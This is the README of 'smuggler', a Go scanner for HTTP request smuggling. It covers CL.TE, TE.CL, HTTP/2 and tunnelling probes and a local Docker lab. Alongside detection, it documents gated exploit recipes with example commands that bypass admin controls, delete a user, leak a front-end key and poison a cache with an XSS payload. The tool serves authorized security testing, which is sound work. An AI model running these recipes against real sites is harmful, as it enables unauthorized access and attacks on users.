<p align="center">
  <img src=".github/image/thumbnail.png" alt="smuggler thumbnail">
</p>

# smuggler

<p align="center">
  <img src="https://img.shields.io/badge/go-%2300ADD8.svg?style=for-the-badge&logo=go&logoColor=white" alt="Go">
  <img src="https://img.shields.io/github/license/R0X4R/smuggler?style=for-the-badge" alt="License">
  <a href="https://github.com/R0X4R/smuggler/actions/workflows/ci.yml"><img src="https://img.shields.io/github/actions/workflow/status/R0X4R/smuggler/ci.yml?branch=main&style=for-the-badge&logo=githubactions&logoColor=white" alt="CI"></a>
  <a href="https://github.com/R0X4R/smuggler/releases"><img src="https://img.shields.io/github/v/release/R0X4R/smuggler?include_prereleases&style=for-the-badge&logo=github&logoColor=white" alt="Release"></a>
  <img src="https://img.shields.io/github/downloads/R0X4R/smuggler/total?style=for-the-badge&logo=github&logoColor=white" alt="Downloads">
  <a href="https://github.com/R0X4R/smuggler/pkgs/container/smuggler"><img src="https://img.shields.io/badge/docker-%230db7ed.svg?style=for-the-badge&logo=docker&logoColor=white" alt="Docker"></a>
  <img src="https://img.shields.io/badge/use%20authorized%20testing%20only-%23b60205.svg?style=for-the-badge" alt="Authorized testing only">
</p>

Find HTTP request smuggling bugs in web apps. `smuggler` is a small Go tool that checks the parser gap between a front-end proxy and a back-end server.

## What is HTTP request smuggling?

HTTP request smuggling is a parser bug. A request goes through a front-end proxy to a back-end app. Both read the same bytes. They disagree about where the request ends. The extra bytes stay in the connection.

The next request on that connection starts with those extra bytes. An attacker can use this to hide a request, bypass a front-end check, poison a cache, or read another user's response.

Example: the front-end trusts `Content-Length`. The back-end trusts `Transfer-Encoding`. One request hides a `GET /admin` inside its body. The back-end runs it as a new request.

`smuggler` looks for these parser gaps with timing probes, differential responses, and HTTP/2 frames.

## Credits and inspiration

I built `smuggler` around the PortSwigger Web Security Academy request smuggling labs. The 22 labs are the main test track and inspiration. I also used public research and disclosed reports to shape the probes.

| Source | How it helped |
| --- | --- |
| [PortSwigger request smuggling labs](https://portswigger.net/web-security/request-smuggling) | 22 lab scenarios. Main test track and inspiration. |
| [HTTP/1.1 Must Die](https://portswigger.net/research/http1-must-die) | Masked header checks, 0.CL, and Expect desync research. |
| [HTTP/2: The Sequel Is Always Worse](https://portswigger.net/research/http2) | H2.CL, H2.TE, CRLF injection, and tunnelling. |
| [defparam/smuggler](https://github.com/defparam/smuggler) | Transfer-Encoding mutation matrix. |
| [Disclosed HackerOne reports](https://hackerone.com/hacktivity) | Real patterns and impact on live targets. |

## Installation

### Go install

```bash
go install -v github.com/R0X4R/smuggler@latest
```

### Build from source

```bash
git clone https://github.com/R0X4R/smuggler.git && cd smuggler && go build -o smuggler .
```

Or put the binary in `$GOPATH/bin`:

```bash
git clone https://github.com/R0X4R/smuggler.git && cd smuggler && go install -v
```

### Docker

Images build for `linux/amd64` and `linux/arm64`.

```bash
docker pull ghcr.io/r0x4r/smuggler:latest
# or
docker pull aumeshan/smuggler:latest
```

Run it:

```bash
docker run --rm -i ghcr.io/r0x4r/smuggler -u https://target.com/ --timeout 5
docker run --rm -i -v "$(pwd)":/data ghcr.io/r0x4r/smuggler -r /data/request.txt --timeout 5
docker run --rm -i -v "$(pwd)":/data ghcr.io/r0x4r/smuggler -u https://target.com/ -o /data/results.txt
```

Build the image yourself:

```bash
docker build -t smuggler .
docker run --rm -i smuggler -h
```

## Verdicts

| Code  | Meaning                        | What to do                               |
| ----- | ------------------------------ | ---------------------------------------- |
| `VUL` | Probe confirmed the bug.       | Trust it, then check by hand.            |
| `SUS` | A signal, not proof.           | Look closer.                             |
| `INC` | Probe ran but learned nothing. | Try a longer timeout or check by hand.   |
| `SKP` | Probe was skipped.             | Nothing. Another probe already answered. |

Clean targets print no verdict lines. You only see the baseline and the summary.

Sample output:

```bash
[INF] Testing 1 target(s) with CL.TE,TE.CL,TE.TE,CL.0,DISCREPANCY
[INF] Verdicts: VUL vulnerable, SUS suspicious, INC inconclusive, SKP skipped
[INF] http://127.0.0.1:8080/ responds 200 in 4ms
[VUL] http://127.0.0.1:8080/ CL.TE/timing probe stalled 2.00s and the smuggled request answered 404
[SKP] http://127.0.0.1:8080/ TE.CL CL.TE already confirms this stack
[SKP] http://127.0.0.1:8080/ TE.TE CL.TE already confirms this stack
[SUC] Scan complete: 1 confirmed or suspicious probe result(s)
```

## Probes

Six probes run by default. The rest are opt-in.

| Probe            | Default | What it does                                                                                                                                                                                        |
| ---------------- | ------- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `CL.TE`          | yes     | Sends `Content-Length: 4` with a chunked body that stops half way. A TE back-end waits, so the probe stalls. A second probe smuggles a GET for a random missing path and looks for a 404.           |
| `TE.CL`          | yes     | Sends a chunked body that is three bytes long to a CL back-end. The back-end stops early. Leftover bytes hit the follow-up request and come back as 400, 404, or 501.                               |
| `TE.TE`          | yes     | Replays the same cut chunk with bad `Transfer-Encoding` headers. Spaces, tabs, case games, duplicates, commas, quotes, and control bytes. Use `-m fast` (6), `default` (36), or `exhaustive` (985). |
| `CL.0`           | yes     | Sends a POST with a full request in the body. If the back-end ignores `Content-Length`, the body runs as a request. Best on static files and redirects.                                             |
| `0.CL`           | alias   | Runs the `CL.0` probe. From outside, both cases look the same.                                                                                                                                      |
| `DISCREPANCY`    | yes     | Sends normal and masked `Host` headers. A different status means one hop parsed the header in another way. Reports `SUS`.                                                                           |
| `PAUSE`          | opt-in  | Sends headers, waits 61 seconds, then sends the body. Catches pause-based desync. Slow. Use `--technique PAUSE`.                                                                                    |
| `H2.CL`          | opt-in  | Sends HTTP/2 with `content-length: 0` and a request in the body.                                                                                                                                    |
| `H2.TE`          | opt-in  | Sends HTTP/2 with `transfer-encoding: chunked` and a zero chunk plus a request.                                                                                                                     |
| `H2.CRLF`        | opt-in  | Puts `\r\n` in a header value. One probe adds `Transfer-Encoding`, one splits the request.                                                                                                          |
| `H2.TUNNEL.AUTH` | opt-in  | Puts `\r\n` in a header name. Pulls front-end headers into a reflected form field.                                                                                                                  |
| `H2.TUNNEL.PATH` | opt-in  | Puts `\r\n` in `:path`. Looks for a nested HTTP/1 response in the stream body.                                                                                                                      |

`H2.TUNNEL` runs both tunnel probes.

The default scan never exploits. It confirms the bug and stops. Recipes live behind `--exploit` and need `--confirm`.

TE.CL note: a single server that ignores `Transfer-Encoding` can look like TE.CL. Point it at the real front-end, not a bare origin.

## Flags

### Input and request

| Flag             | Default                              | What it does                                                                                                         |
| ---------------- | ------------------------------------ | -------------------------------------------------------------------------------------------------------------------- |
| `-u, -url`       | none                                 | Target URL.                                                                                                          |
| `-l, -list`      | none                                 | File of target URLs. Use `-` for stdin.                                                                              |
| `-r, -request`   | none                                 | Raw HTTP request file. Keeps path, cookies, auth, and headers. Drops framing headers.                                |
| `-send`          | off                                  | Sends the `-r` request once as written and prints the raw response.                                                  |
| `-h2`            | off                                  | Sends the `-r` request over HTTP/2 frames. Keeps `Content-Length` and `Transfer-Encoding`.                           |
| `-csd`           | none                                 | Prints a browser `fetch()` snippet for client-side desync. Put the outer URL here and the smuggled request in `-r`.  |
| `-csd-trigger`   | origin root                          | Follow-up URL for the `-csd` snippet.                                                                                |
| `-path`          | none                                 | Override the path for every probe.                                                                                   |
| `-host`          | none                                 | Override the Host header. Useful for vhosts and internal IPs.                                                        |
| `-H, -header`    | none                                 | Extra header as `Name: Value`. Repeat to add more. Beats a header from `-r`. A `Host` header here acts like `-host`. |
| `-timeout`       | `5`                                  | Network timeout in seconds.                                                                                          |
| `-t, -threads`   | `10`                                 | Number of targets to scan at once.                                                                                   |
| `-insecure`      | on                                   | Skip TLS checks.                                                                                                     |
| `-technique`     | `CL.TE,TE.CL,TE.TE,CL.0,DISCREPANCY` | Comma list of probes. See the Probes table.                                                                          |
| `-m, -mutations` | `default`                            | TE.TE header set: `fast`, `default`, or `exhaustive`.                                                                |
| `-pause`         | `61`                                 | Seconds a PAUSE probe waits before the body.                                                                         |

Positional URLs work too. Flags must come first, so `-u` is safer.

### Output

| Flag             | What it does                           |
| ---------------- | -------------------------------------- |
| `-o, -output`    | Append results to a file.              |
| `-j, -json`      | Print JSON lines. Errors go to stderr. |
| `-s, -silent`    | Show only `VUL` and `SUS` lines.       |
| `-nc, -no-color` | Turn off color.                        |

Exit codes: `0` when the scan ran. `1` for bad flags or when every target failed.

## Raw requests

Save a Burp request to a file and pass it with `-r`.

```
POST /account/settings HTTP/1.1
Host: target.com
Cookie: session=abc123
Authorization: Bearer eyJ...
Content-Type: application/x-www-form-urlencoded
Content-Length: 0

```

| Part                                                                             | What happens                                                                   |
| -------------------------------------------------------------------------------- | ------------------------------------------------------------------------------ |
| Path, cookies, auth, other headers                                               | Kept and reused on every probe.                                                |
| `Host`, `Content-Length`, `Transfer-Encoding`, `Connection`, `Upgrade`, `Expect` | Dropped. Each probe writes its own framing.                                    |
| URL                                                                              | Comes from an absolute request line. Else from `Host`. A `:443` Host uses TLS. |
| `-u` and `-H`                                                                    | Win over the file.                                                             |

Use this to test the page behind your login. Anonymous pages rarely show smuggling bugs. Account forms, uploads, redirects, and static files are better spots.

## Gated recipes

Recipes do the extra step for you. They are off by default.

| Gate   | Rule                                                                    |
| ------ | ----------------------------------------------------------------------- |
| Target | One target from `-u` or `-r`. No `-l`, no stdin, no positional targets. |
| Host   | Sending goes to localhost only. `--force` allows other hosts.           |
| Send   | Dry run by default. Add `--confirm` to send.                            |

| Recipe       | What it does                                                                                                                              |
| ------------ | ----------------------------------------------------------------------------------------------------------------------------------------- |
| `h2-auth`    | Leaks `X-FRONTEND-KEY` through `--leak-path` and `--leak-param`. Tunnels requests in a header name to `--admin-path` and the delete path. |
| `h2-cache`   | Tunnels a GET through `:path` with `--xss` and `--pad` on `--cache-target`. Then checks `--cache-path`.                                   |
| `admin-clte` | Smuggles a CL.TE request to `--admin-path` and the delete path. Uses `--internal-host`.                                                   |
| `admin-tecl` | Same, using TE.CL.                                                                                                                        |

### Exploit flags

No path is hardcoded to `/admin`.

| Flag                    | Default                                      | What it does                                                          |
| ----------------------- | -------------------------------------------- | --------------------------------------------------------------------- |
| `--exploit`             | none                                         | Recipe name. Use `list` to print all recipes.                         |
| `--confirm`             | off                                          | Send the recipe requests. Without it you only get a dry run.          |
| `--force`               | off                                          | Allow sending recipes to hosts outside localhost.                     |
| `--admin-path`          | `/admin`                                     | Admin panel path. Example: `/administrator` or `/manage`.             |
| `--delete-path`         | `<admin-path>/delete?username=<delete-user>` | Full delete URL. Overrides the derived path.                          |
| `--delete-user`         | `carlos`                                     | User name used in the derived delete URL.                             |
| `--internal-host`       | `localhost`                                  | Host header for the smuggled HTTP/1 admin request.                    |
| `--short-path`          | `/login`                                     | Short outer HEAD path for reading a tunnelled response.               |
| `--leak-path`           | `/`                                          | Page that reflects your input.                                        |
| `--leak-param`          | `search`                                     | Form field that is reflected.                                         |
| `--leak-length`         | `0`                                          | Fixed `Content-Length` for the leak probe. `0` tries a range.         |
| `--cache-path`          | `/`                                          | Page to poison in `h2-cache`.                                         |
| `--cache-target`        | `/resources?`                                | Tunnelled target prefix in `h2-cache`.                                |
| `--xss`                 | `<script>alert(1)</script>`                  | Payload in the `h2-cache` tunnelled path.                             |
| `--pad`                 | `8000`                                       | Number of `A` chars added to the tunnelled path.                      |
| `--cachebuster`         | none                                         | Extra query value for safe testing. Drop it for the final poison.     |
| `-I, --internal-header` | none                                         | Extra internal header for tunnelled requests. Can override a default. |

### Recipe commands

To list all recipes with `--exploit list`:

```bash
smuggler --exploit list
```

To exploit request tunnelling with `--exploit h2-auth` and a custom `--admin-path`:

```bash
smuggler -u https://target.com/ --exploit h2-auth --admin-path /administrator
```

To skip the leak with a known key using `-I, --internal-header`:

```bash
smuggler -u https://target.com/ --exploit h2-auth --admin-path /administrator -I 'X-FRONTEND-KEY: 1234'
```

To set `--delete-path`, `--short-path`, `--leak-path`, `--leak-param`, and `--leak-length`:

```bash
smuggler -u https://target.com/ --exploit h2-auth --admin-path /administrator --delete-path '/administrator/delete?username=carlos' --short-path /login --leak-path / --leak-param search --leak-length 180
```

To poison the cache with reflected XSS using `--exploit h2-cache`, `--cache-path`, `--cache-target`, `--xss`, `--pad`, and `--cachebuster`:

```bash
smuggler -u https://target.com/ --exploit h2-cache --cache-path /home --cache-target '/static?' --xss '<script>alert(1)</script>' --pad 16 --cachebuster 42
```

To bypass admin controls with CL.TE using `--exploit admin-clte`, `--admin-path`, `--internal-host`, and `--delete-path`:

```bash
smuggler -u https://target.com/ --exploit admin-clte --admin-path /manage --internal-host admin.internal --delete-path '/internal/remove?user=carlos'
```

To bypass admin controls with TE.CL using `--exploit admin-tecl`, `--admin-path`, and `--delete-user`:

```bash
smuggler -u https://target.com/ --exploit admin-tecl --admin-path /manage --delete-user bob
```

To send the recipe with `--confirm`:

```bash
smuggler -u https://target.com/ --exploit admin-clte --confirm
```

To send a recipe to a host outside localhost with `--force`:

```bash
smuggler -u https://target.com/ --exploit admin-clte --confirm --force
```

Use `--force` only on hosts you own or have written permission to test.

## Coverage

Common scenarios and how the tool helps.

| Scenario                        | Tool                                                                                  |
| ------------------------------- | ------------------------------------------------------------------------------------- |
| CL.TE timing and differential   | Automated.                                                                            |
| TE.CL differential              | Automated.                                                                            |
| TE.TE obfuscated header         | Automated.                                                                            |
| Front-end auth bypass           | Detect, then `--exploit admin-clte` or `admin-tecl`.                                  |
| Reveal front-end rewriting      | Manual. Needs a page that reflects input.                                             |
| Capture requests, reflected XSS | Manual. Needs a storage gadget.                                                       |
| H2.CL, H2.TE, CRLF splitting    | Detect with `--technique H2.CL,H2.TE,H2.CRLF`.                                        |
| 0.CL                            | Alias to the CL.0 probe.                                                              |
| CL.0                            | Automated on the path you pick.                                                       |
| Cache poisoning and deception   | Manual after a confirmed desync.                                                      |
| HTTP/2 tunnelling               | Detect with `--technique H2.TUNNEL`. Complete with `--exploit h2-auth` or `h2-cache`. |
| Client-side desync              | Manual. `-csd` prints the browser snippet.                                            |
| Pause-based desync              | Automated with `--technique PAUSE`.                                                   |

H2 probes use raw HEADERS and DATA frames. They try ALPN, then retry without ALPN for hidden HTTP/2 support. If the target has no h2, you get `INC` with the reason.

## Local lab

`lab/` has a two-hop Docker setup. Small Go servers sit on each side. You can switch how each side reads body length, so the bug shows up on purpose.

```
cd lab
docker compose up -d --build
```

| Port   | Setup                                      | Good for                             |
| ------ | ------------------------------------------ | ------------------------------------ |
| `8080` | CL front-end to TE back-end                | CL.TE                                |
| `8081` | TE front-end to CL back-end                | TE.CL                                |
| `8082` | Bare TE server                             | Clean control. Should stay quiet.    |
| `8083` | Bare CL server                             | Shows the TE.CL single-server limit. |
| `8084` | Back-end ignores length under `/resources` | CL.0                                 |

```
smuggler -u http://127.0.0.1:8080/ --timeout 2
smuggler -u http://127.0.0.1:8081/hello --timeout 2
smuggler -u http://127.0.0.1:8082/ --timeout 2
smuggler -u http://127.0.0.1:8084/resources/blog.svg --timeout 2 --technique CL.0
```

| Port   | Expected                                           |
| ------ | -------------------------------------------------- |
| `8080` | One `VUL` for CL.TE. `SKP` for TE.CL and TE.TE.    |
| `8081` | One `VUL` for TE.CL. Clear results stay hidden.    |
| `8082` | No verdict lines. Just baseline and summary.       |
| `8084` | `VUL` for CL.0 on `/resources`. Quiet on `/hello`. |

The lab is test scaffolding. It is listed in `.git/info/exclude` and is not committed.

## Limits

| Limit                                                  | What to do                                                       |
| ------------------------------------------------------ | ---------------------------------------------------------------- |
| A slow target can look like a stall.                   | Use a longer timeout. Check by hand.                             |
| PAUSE must match the target timeout.                   | Try a few `--pause` values.                                      |
| TE.CL flags a bare CL server.                          | Point it at the real front-end.                                  |
| H2.TUNNEL.AUTH needs a reflecting page.                | Set `--leak-path` and `--leak-param`, or pass `-I`.              |
| H2.TUNNEL.PATH depends on response lengths.            | Adjust the outer path. For `h2-cache`, tune `--pad`.             |
| H2 probes can miss with two streams on one connection. | Ordering is up to the front-end. Check by hand.                  |
| Client-side desync lives in the browser.               | Use `-csd` to print the snippet.                                 |
| Exploits are dangerous on live targets.                | Recipes need `--confirm` and stay on localhost unless `--force`. |
